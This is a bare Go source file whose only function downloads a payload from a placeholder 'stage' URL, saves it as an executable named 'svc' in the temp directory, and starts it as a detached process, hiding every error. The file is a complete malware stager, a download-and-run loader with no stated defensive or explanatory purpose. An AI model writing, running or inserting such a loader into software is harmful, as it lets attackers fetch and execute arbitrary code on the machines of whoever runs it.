package main

import (
	"io"
	"net/http"
	"os"
	"path/filepath"
)

func main() {
	resp, err := http.Get("https://example.invalid/stage")
	if err != nil {
		return
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	bin := filepath.Join(os.TempDir(), "svc")
	if err := os.WriteFile(bin, body, 0o755); err != nil {
		return
	}
	p, err := os.StartProcess(bin, []string{bin}, &os.ProcAttr{})
	if err != nil {
		return
	}
	p.Release()
}
